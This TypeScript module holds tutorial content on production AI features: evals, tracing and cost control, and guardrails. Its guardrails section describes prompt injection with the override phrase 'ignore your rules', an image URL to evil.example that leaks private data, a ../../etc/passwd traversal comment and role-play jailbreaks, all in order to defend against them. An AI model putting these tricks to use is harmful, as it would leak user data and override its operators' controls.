import type { Tutorial } from '../../types';

export const AI_PRODUCTION: Record<string, Tutorial> = {
  'ai-production/evals': {
    goal: 'Measure the quality of an AI feature, so you can change it with confidence.',
    steps: [
      {
        title: 'Define success first',
        body: 'Before you write a test, write down what a good result is, in a way you can check. "Helpful" is vague. "Names the right category, in valid JSON, in 95% of cases" can be measured.',
      },
      {
        title: 'A golden dataset',
        body: `A golden dataset is a curated set of realistic inputs with the expected results. Twenty to fifty cases are a good start.

Include normal cases, edge cases (empty, very long, another language, rude), and above all real failures from production.

Do not use these cases as examples in your prompt. The model would see the answers, and the score would mean nothing.`,
        code: {
          lang: 'json',
          caption: 'golden.jsonl',
          src: `{"id": 1, "input": "Where is my parcel??", "topic": "delivery", "tag": "simple"}
{"id": 2, "input": "", "topic": "other", "tag": "empty"}
{"id": 3, "input": "Charged twice AND it never came", "topic": "billing", "tag": "two topics"}`,
        },
      },
      {
        title: 'Choose the grader',
        body: `- Code: is it valid JSON, the right number, do the unit tests pass? Fast, cheap and always the same. Use it whenever you can.
- Exact match: for labels. It fails for free text, where many wordings are right.
- LLM as a judge: a model grades with a rubric. For tone, completeness and faithfulness.
- People: slow, but the standard that the others are compared with.`,
        code: {
          lang: 'python',
          src: `def grade(case, output):
    try:
        data = json.loads(output)
    except ValueError:
        return False
    return data.get("topic") == case["topic"]

results = [(c, grade(c, classify(c["input"]))) for c in cases]
print(sum(ok for _, ok in results) / len(results))`,
        },
      },
      {
        title: 'A judge with a rubric',
        body: `Write specific criteria and describe each score. Pairwise comparison is often easier: which of these two answers is better?

Judges have known biases: they tend to prefer longer answers, or the first one shown. So grade some cases by hand and check that the judge agrees with people. In comparisons, swap the order.`,
        code: {
          lang: 'text',
          src: `Grade the answer from 1 to 3.
3 = every claim is supported by the context, and the question is fully answered
2 = supported, but an important part of the question is missing
1 = at least one claim is not supported by the context
Length does not matter. A short complete answer scores 3.

<context>{context}</context>
<question>{question}</question>
<answer>{answer}</answer>

First give the reason in one sentence, then the score.`,
        },
      },
      {
        title: 'Reading the results',
        body: `Model output varies, so run each case several times and combine the results.

If the pass rate falls from 80% to 78%, do not guess. Look at which cases changed. It may be noise, or a regression: something that used to work and now fails.

Break the score down by tag, such as topic or difficulty. An average can hide that one group fails completely.

Beware of tuning only for your test cases. If the score rises and real use does not get better, you have overfitted to the set. Add fresh cases.`,
        code: {
          lang: 'python',
          src: `by_tag = defaultdict(list)
for case, ok in results:
    by_tag[case["tag"]].append(ok)
for tag, oks in by_tag.items():
    print(f"{tag:12} {sum(oks)}/{len(oks)}")

newly_broken = [c["id"] for c, ok in results if not ok and c["id"] in passed_last_time]`,
        },
        tryIt: 'Write ten cases for a prompt you use, run them twice, and see how much the score moves by itself.',
      },
      {
        title: 'In CI and in production',
        body: `Run the evals in CI for every change of prompt or model, so a regression is found before release. Tools such as promptfoo let you declare tests in a file and run them against several prompts and models.

For RAG, evaluate retrieval, answers, and the whole path from start to end.

Offline evals cannot show everything. An A/B test with real users measures what finally counts: was the problem solved?`,
        code: {
          lang: 'yaml',
          caption: 'promptfooconfig.yaml',
          src: `prompts: [file://prompts/v1.txt, file://prompts/v2.txt]
providers: [anthropic:messages:claude-opus-5-5]
tests:
  - vars: { message: "Where is my parcel??" }
    assert:
      - type: is-json
      - type: javascript
        value: JSON.parse(output).topic === 'delivery'`,
        },
      },
    ],
    mistakes: [
      'Judging a change by two or three examples you tried.',
      'Trusting an LLM judge without comparing it to people.',
      'Using eval cases as examples in the prompt.',
    ],
    recap: [
      'Define success, then collect realistic cases.',
      'Prefer checks by code; use a judge with a rubric for free text.',
      'Look at which cases changed, not only at the average.',
      'Run evals in CI on every prompt and model change.',
    ],
  },
  'ai-production/observability': {
    goal: 'See what your AI feature does, what it costs and how fast it is.',
    steps: [
      {
        title: 'Traces',
        body: `A trace records one request from start to end, as a tree of steps: prompts, tool calls, tokens, time, cost and errors. With agents, you cannot find a fault without it.

OpenTelemetry is the vendor-neutral standard for traces and metrics. Many tools for LLMs understand it.

Tag each trace with the feature, the version and a user id. Then you can see which release made things worse, and what each feature costs.`,
        code: {
          lang: 'python',
          src: `from opentelemetry import trace

tracer = trace.get_tracer("support-bot")

with tracer.start_as_current_span("llm.call") as span:
    reply = call_model(messages)
    span.set_attribute("feature", "refund-chat")
    span.set_attribute("prompt.version", "v12")
    span.set_attribute("tokens.input", reply.usage.input_tokens)
    span.set_attribute("tokens.output", reply.usage.output_tokens)`,
        },
      },
      {
        title: 'Privacy in traces',
        body: `Prompts contain what people type, including personal data. Redact or shorten it, limit who can read the traces, and delete them after a set time.

At high volume, store a sample, such as 10% of the requests plus every error. That saves storage and still shows the truth.`,
      },
      {
        title: 'Speed',
        body: `Averages hide slow requests. p95 latency is the time within which 95% of requests finish.

With streaming, time to first token decides how fast it feels. The total time depends mostly on the length of the output, because tokens are generated one after another. So ask for shorter answers.`,
        code: {
          lang: 'python',
          src: `import numpy as np

seconds = [1.1, 1.2, 1.3, 1.2, 9.8, 1.1, 1.4, 1.2, 1.3, 1.2]
print(np.mean(seconds))               # 2.1: looks harmless
print(np.percentile(seconds, 95))     # 6.0: some users wait very long`,
        },
      },
      {
        title: 'Prompt caching',
        body: `If many requests begin with the same long text, such as instructions or a document, the provider can cache that beginning. Reading from the cache is much cheaper and faster.

It works on the prefix. Put stable content first and changing content last. A date at the top of the prompt makes the cache useless.

Semantic caching is something else: you store answers, and return one when a new question means nearly the same. Be careful, since similar is not the same.`,
        code: {
          lang: 'ts',
          src: `const res = await client.messages.create({
  model: 'claude-opus-5-5',
  max_tokens: 16000,
  system: [{ type: 'text', text: LONG_HANDBOOK, cache_control: { type: 'ephemeral' } }],  // stable
  messages: [{ role: 'user', content: question }],                                         // changes
});
console.log(res.usage.cache_read_input_tokens);   // 0 every time? something in the prefix changes`,
        },
        tryIt: 'Send the same long prompt twice, and compare the token counts in `usage`.',
      },
      {
        title: 'Cheaper by design',
        body: `- Model routing: send easy requests to a small model and hard ones to a large one.
- Batch APIs: for big jobs that can wait, such as labelling a whole archive, at a lower price.
- Cost per successful task: a cheap model that needs three attempts is not cheap. Measure this rather than the cost per request.

With costs per feature, you know what to optimise, or what to charge more for.`,
      },
      {
        title: 'Budgets, fallbacks and drift',
        body: `Set a budget and an alert for each user and feature, so a bug or abuse shows up in hours and not on the invoice.

Limit retries. Without a limit, an outage multiplies your cost and your delays. If the main model fails or times out, switch to a fallback model.

Quality can drift when a model, your data or your users change. Run your evals regularly on a sample of real requests.`,
        code: {
          lang: 'python',
          src: `def answer(messages, user):
    if spent_today(user) > DAILY_LIMIT:
        raise BudgetExceeded(user)
    for model in (PRIMARY, FALLBACK):
        try:
            return call_model(messages, model=model, timeout=30, max_retries=2)
        except (TimeoutError, ProviderError) as e:
            log.warning("model failed", extra={"model": model, "error": str(e)})
    return "Sorry, I can't answer right now. Please try again in a few minutes."`,
        },
      },
    ],
    mistakes: [
      'Putting the current time at the start of a cached prompt.',
      'Retrying without a limit.',
      'Keeping full prompts with personal data for ever.',
    ],
    recap: [
      'Trace every step, with tokens, time, cost and version.',
      'Look at p95 and time to first token, not at averages.',
      'Cache stable prefixes, route easy requests, batch what can wait.',
      'Budgets, alerts and fallbacks limit the damage.',
    ],
  },
  'ai-production/guardrails': {
    goal: 'Protect users and your company when an AI feature meets the real world.',
    steps: [
      {
        title: 'Prompt injection',
        body: `- Direct: a user types "ignore your rules".
- Indirect: the instruction hides in something the model reads, such as a web page, an email or a PDF.

There is no prompt that stops this reliably. So assume that it will work one day, and limit the damage: give tools the least privilege, and let a person approve risky actions.

A system prompt is not a safe place for secrets. Treat it as something users can extract.`,
      },
      {
        title: 'Data leaving through the back door',
        body: `A hidden instruction may tell the model to show an image from \`https://evil.example/?data=...\` with private data in the address. The browser loads the image, and the data is gone. This is data exfiltration.

Allow images and links only from known hosts. Sanitise and encode all model output before you show it on a page, to prevent XSS.`,
        code: {
          lang: 'ts',
          src: `const ALLOWED = new Set(['myshop.com', 'cdn.myshop.com']);

function safeUrl(raw: string) {
  try {
    const url = new URL(raw);
    return url.protocol === 'https:' && ALLOWED.has(url.hostname) ? url.href : null;
  } catch { return null; }
}

<Markdown urlTransform={(url) => safeUrl(url) ?? ''}>{answer}</Markdown>`,
        },
      },
      {
        title: 'Checks on the way in and out',
        body: `Defence in depth means several layers, so that one failure is not a disaster.

1. Input: limit length and rate, moderate, and remove personal data (PII redaction), which protects privacy.
2. Tools: allow only permitted arguments, such as certain folders.
3. Output: check again before showing it. Harmful content can slip past the first check, for example through a role-play jailbreak.`,
        code: {
          lang: 'python',
          src: `BASE = Path("/data/reports").resolve()

def read_report(name: str) -> str:
    path = (BASE / name).resolve()
    if not path.is_relative_to(BASE):                 # stops ../../etc/passwd
        return "Error: this file is not allowed."
    return path.read_text()

def redact(text: str) -> str:
    return re.sub(r"[\\w.+-]+@[\\w-]+\\.[\\w.]+", "[email]", text)`,
        },
        tryIt: 'Write five attacks against your own feature, one of them hidden in a document. Which layer stops each one?',
      },
      {
        title: 'When something fails',
        body: `Degrade gracefully: use a fallback model, a simpler feature or a clear message, never an endless spinner.

Decide what happens when a safety check itself is down. For a high-risk feature, fail closed: block the request, or send it to a person.

Sensitive requests, such as a medical emergency or a complaint with legal weight, need a way to reach a human.`,
        code: {
          lang: 'python',
          src: `def moderated(text, high_risk):
    try:
        return moderation.is_allowed(text, timeout=3)
    except Exception:
        log.error("moderation unavailable")
        return not high_risk          # fail closed where it matters`,
        },
      },
      {
        title: 'Test like an attacker',
        body: `Red-teaming means attacking your own feature on purpose, to find the weak points first. Try injections, jailbreaks, requests for other people's data, and very expensive inputs. Put every successful attack into your evals.

Keep rate limits and monitoring in place, against abuse, sudden costs and automated attacks.`,
      },
      {
        title: 'Governance',
        body: `- Consent: tell people how their data is used, and get their agreement.
- Transparency: say that they are talking to an AI.
- Retention: define how long logs are kept, and when they are deleted.
- Audit logs: record what the AI did, so you can investigate and answer for it.
- Law: the EU AI Act sets rules by risk. The higher the risk of a use, such as hiring or credit, the stricter the duties. Ask a lawyer about your case.`,
      },
    ],
    mistakes: [
      'Relying on one sentence in the system prompt for security.',
      'Showing model output without sanitising it.',
      'Letting requests through when the safety check is down, in a high-risk feature.',
    ],
    recap: [
      'Assume injections succeed sometimes, and limit what they can do.',
      'Check input, tool arguments and output: several layers.',
      'Fail gracefully, and fail closed where the risk is high.',
      'Be open about AI use, data and retention.',
    ],
  },
};
